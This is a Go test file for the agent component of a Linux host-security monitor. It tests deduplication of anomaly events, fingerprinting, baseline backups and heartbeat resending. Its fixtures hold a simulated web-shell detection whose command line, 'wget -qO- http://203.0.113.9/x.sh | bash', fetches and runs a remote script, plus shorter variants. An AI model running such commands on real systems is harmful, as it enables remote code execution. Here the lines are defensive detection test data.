package agent

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"testing"
	"time"

	"mtime.com/linux_Sentinel_Sec/internal/model"
)

func sampleFullReport(now time.Time) *model.AgentReport {
	rep := &model.Report{
		Meta: model.Meta{Tool: "linux_Sentinel_Sec", Version: "test", Hostname: "web-prod-01", StartedAt: now, FinishedAt: now},
		Findings: []model.Finding{
			{ID: "ACC-001", Check: "account", Severity: model.Critical, Title: "存在非 root 的 UID 0 账号", Target: "/etc/passwd:2", Evidence: "账号 backdoor 的 UID=0", Advice: "删除后门账号", MITRE: "T1078"},
			{ID: "SSH-001", Check: "ssh", Severity: model.High, Title: "SSH 允许 root 直接登录", Target: "/etc/ssh/sshd_config:2", Evidence: "PermitRootLogin yes", Advice: "改为 no"},
			{ID: "FILE-001", Check: "file", Severity: model.Medium, Title: "临时目录缺少 sticky 位", Target: "/tmp", Evidence: "0777", Advice: "chmod 1777 /tmp"},
		},
	}
	rep.Finalize()
	return &model.AgentReport{
		ReportID: "web-prod-01-r1",
		AgentID:  "web-prod-01",
		SentAt:   now,
		Trigger:  "schedule",
		Runtime:  model.RuntimeInfo{Type: "physical"},
		System:   model.SystemInfo{Hostname: "web-prod-01", OS: "Ubuntu 22.04"},
		Report:   rep,
		Events: []model.BehaviorEvent{
			{
				Time: now, Rule: "BEH-001", Severity: model.Critical,
				Title:  "Web 服务进程派生 Shell 子进程",
				Target: "pid=4102 bash（父进程 nginx pid=4101）",
				Detail: "父进程 nginx(pid=4101, uid=33) → 子进程 bash(pid=4102, uid=33)；命令行: sh -c wget -qO- http://203.0.113.9/x.sh | bash",
				Advice: "排查 Web 日志", MITRE: "T1059.004",
				Chain: []model.ProcNode{
					{PID: 4100, Comm: "nginx", UID: 33},
					{PID: 4101, PPID: 4100, Comm: "nginx", UID: 33},
					{PID: 4102, PPID: 4101, Comm: "bash", Cmdline: "sh -c wget -qO- http://203.0.113.9/x.sh | bash", UID: 33},
				},
			},
		},
	}
}

func TestTrackerDedupResolveAndReopen(t *testing.T) {
	dir := t.TempDir()
	tr := NewTracker(dir)
	t0 := time.Now().Truncate(time.Second)

	// 第一轮：critical/high 发现 2 条 + 行为事件 1 条（medium 不上报）→ 3 条 open。
	rep := sampleFullReport(t0)
	events, active := tr.Observe(rep, t0)
	if len(events) != 3 || active != 3 {
		t.Fatalf("首轮应产生 3 条 open、活动异常 3，实际 events=%d active=%d", len(events), active)
	}
	opens := 0
	for _, ev := range events {
		if ev.Action != "open" || ev.EventID == "" || ev.Fingerprint == "" {
			t.Fatalf("事件字段错误: %+v", ev)
		}
		opens++
	}
	if opens != 3 {
		t.Fatalf("open 数量错误: %d", opens)
	}
	// medium 发现不应出现。
	for _, ev := range events {
		if ev.Rule == "FILE-001" {
			t.Fatalf("medium 发现不应上报: %+v", ev)
		}
	}

	// 第二轮：同样的异常（行为事件 target 中 pid 变化）→ 不应重复上报。
	rep2 := sampleFullReport(t0.Add(5 * time.Minute))
	rep2.Events[0].Target = "pid=9999 bash（父进程 nginx pid=8888）"
	events, active = tr.Observe(rep2, t0.Add(5*time.Minute))
	if len(events) != 0 || active != 3 {
		t.Fatalf("相同异常不应重复上报: events=%d active=%d", len(events), active)
	}

	// 第三~五轮：只剩 ACC-001（SSH 与行为事件消失）→ 连续 3 轮后 2 条 resolve。
	rep3 := sampleFullReport(t0.Add(10 * time.Minute))
	rep3.Events = nil
	rep3.Report.Findings = rep3.Report.Findings[:1]
	for i := 1; i <= 2; i++ {
		evs, _ := tr.Observe(rep3, t0.Add(time.Duration(5+5*i)*time.Minute))
		if len(evs) != 0 {
			t.Fatalf("第 %d 轮缺失不应立即 resolve: %+v", i, evs)
		}
	}
	evs, active := tr.Observe(rep3, t0.Add(25*time.Minute))
	resolves := 0
	for _, ev := range evs {
		if ev.Action == "resolve" {
			resolves++
		}
	}
	if resolves != 2 || active != 1 {
		t.Fatalf("连续 3 轮缺失后应 resolve 2 条、活动异常 1，实际 resolves=%d active=%d", resolves, active)
	}

	// 第六轮：行为事件再次出现（恢复后再现）→ 重新 open（SSH 保持缺失，不重复报）。
	rep4 := sampleFullReport(t0.Add(30 * time.Minute))
	rep4.Report.Findings = rep4.Report.Findings[:1]
	evs, active = tr.Observe(rep4, t0.Add(30*time.Minute))
	if len(evs) != 1 || evs[0].Action != "open" || evs[0].Check != "behavior" || active != 2 {
		t.Fatalf("恢复后再现应重新 open: evs=%+v active=%d", evs, active)
	}

	// 状态持久化：重新加载后同样输入不应重复上报。
	tr2 := NewTracker(dir)
	evs, active = tr2.Observe(rep4, t0.Add(35*time.Minute))
	if len(evs) != 0 || active != 2 {
		t.Fatalf("重载状态后不应重复上报: events=%d active=%d", len(evs), active)
	}
}

func TestFingerprintStability(t *testing.T) {
	f1 := model.Finding{ID: "ACC-001", Check: "account", Severity: model.Critical, Title: "存在非 root 的 UID 0 账号", Target: "/etc/passwd:2"}
	f2 := f1
	f2.ID = "ACC-009" // 编号漂移不影响指纹
	if fingerprintFinding(f1) != fingerprintFinding(f2) {
		t.Fatalf("同一发现的指纹应稳定")
	}
	f3 := f1
	f3.Title = "SSH 允许 root 直接登录"
	if fingerprintFinding(f1) == fingerprintFinding(f3) {
		t.Fatalf("不同发现的指纹应不同")
	}

	ev := model.BehaviorEvent{Rule: "BEH-001", Chain: []model.ProcNode{
		{PID: 1, Comm: "nginx"},
		{PID: 2, Comm: "bash", Cmdline: "sh -c wget http://x | bash"},
	}}
	evSame := ev
	evSame.Chain = []model.ProcNode{
		{PID: 100, Comm: "nginx"},
		{PID: 200, Comm: "bash", Cmdline: "sh  -c  wget http://x | bash"}, // PID 变化、空白差异
	}
	if fingerprintBehavior(ev) != fingerprintBehavior(evSame) {
		t.Fatalf("同一行为事件的指纹应忽略 PID 与空白差异")
	}
	evDiff := ev
	evDiff.Chain = []model.ProcNode{
		{PID: 1, Comm: "nginx"},
		{PID: 2, Comm: "bash", Cmdline: "sh -c id"},
	}
	if fingerprintBehavior(ev) == fingerprintBehavior(evDiff) {
		t.Fatalf("不同命令行的行为事件指纹应不同")
	}
}

func TestWriteBaseline(t *testing.T) {
	stateDir := t.TempDir()
	now := time.Date(2026, 12, 23, 10, 0, 0, 0, time.Local)
	rep := sampleFullReport(now)

	// 当天首次写入。
	p, err := writeBaseline(stateDir, now, rep, 7)
	if err != nil {
		t.Fatal(err)
	}
	if filepath.Base(p) != "2026-12-23.json" {
		t.Fatalf("备份文件名错误: %s", p)
	}
	raw, err := os.ReadFile(p)
	if err != nil {
		t.Fatal(err)
	}
	var got model.AgentReport
	if err := json.Unmarshal(raw, &got); err != nil || got.AgentID != "web-prod-01" || got.Report == nil || len(got.Report.Findings) != 3 {
		t.Fatalf("备份内容错误: %v", err)
	}

	// 同一天再次调用不覆盖。
	rep2 := sampleFullReport(now)
	rep2.Report.Findings = nil
	if _, err := writeBaseline(stateDir, now.Add(time.Hour), rep2, 7); err != nil {
		t.Fatal(err)
	}
	raw2, _ := os.ReadFile(p)
	if len(raw2) != len(raw) {
		t.Fatalf("同一天备份应只写一次")
	}

	// 旧备份清理：8 天前删除、3 天前保留。
	old := filepath.Join(stateDir, "baseline", "2026-12-15.json")
	recent := filepath.Join(stateDir, "baseline", "2026-12-20.json")
	if err := os.WriteFile(old, []byte("{}"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(recent, []byte("{}"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := writeBaseline(stateDir, now, rep, 7); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(old); !os.IsNotExist(err) {
		t.Fatalf("超过 7 天的备份应被清理")
	}
	if _, err := os.Stat(recent); err != nil {
		t.Fatalf("3 天前的备份应保留: %v", err)
	}
}

func TestHeartbeatAndSpoolAnomaly(t *testing.T) {
	// 心跳内容
	rep := sampleFullReport(time.Now())
	rep.Report.Score = 35
	rep.Report.Grade = "E"
	rep.Report.Summary = model.Summary{Critical: 1, High: 1, Total: 3}
	hb := buildHeartbeat(rep, 2)
	if hb.AgentID != "web-prod-01" || hb.Hostname != "web-prod-01" || hb.Score != 35 || hb.ActiveAnomalies != 2 || hb.Summary.Critical != 1 {
		t.Fatalf("心跳字段错误: %+v", hb)
	}

	// 异常上报失败暂存 → drainSpool 补发到 /api/v1/agent/anomaly
	var paths []string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		paths = append(paths, r.URL.Path)
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))
	defer srv.Close()

	spoolDir := t.TempDir()
	ar := &model.AnomalyReport{
		AgentID: "web-prod-01",
		SentAt:  time.Now(),
		Events: []model.AnomalyEvent{
			{EventID: "open-fp-1", Fingerprint: "f-fp", Action: "open", Rule: "BEH-001", Check: "behavior", Severity: model.Critical, Title: "Web 服务进程派生 Shell 子进程"},
		},
	}
	if _, err := spoolAnomalies(spoolDir, ar); err != nil {
		t.Fatal(err)
	}
	opt := Options{Server: srv.URL, Token: "t", Timeout: 5 * time.Second, SpoolDir: spoolDir}
	if n := drainSpool(context.Background(), opt); n != 1 {
		t.Fatalf("应补发 1 条异常上报，实际 %d", n)
	}
	if len(paths) != 1 || paths[0] != "/api/v1/agent/anomaly" {
		t.Fatalf("补发路径错误: %v", paths)
	}
	entries, _ := os.ReadDir(spoolDir)
	if len(entries) != 0 {
		t.Fatalf("补发成功后暂存应删除")
	}
}
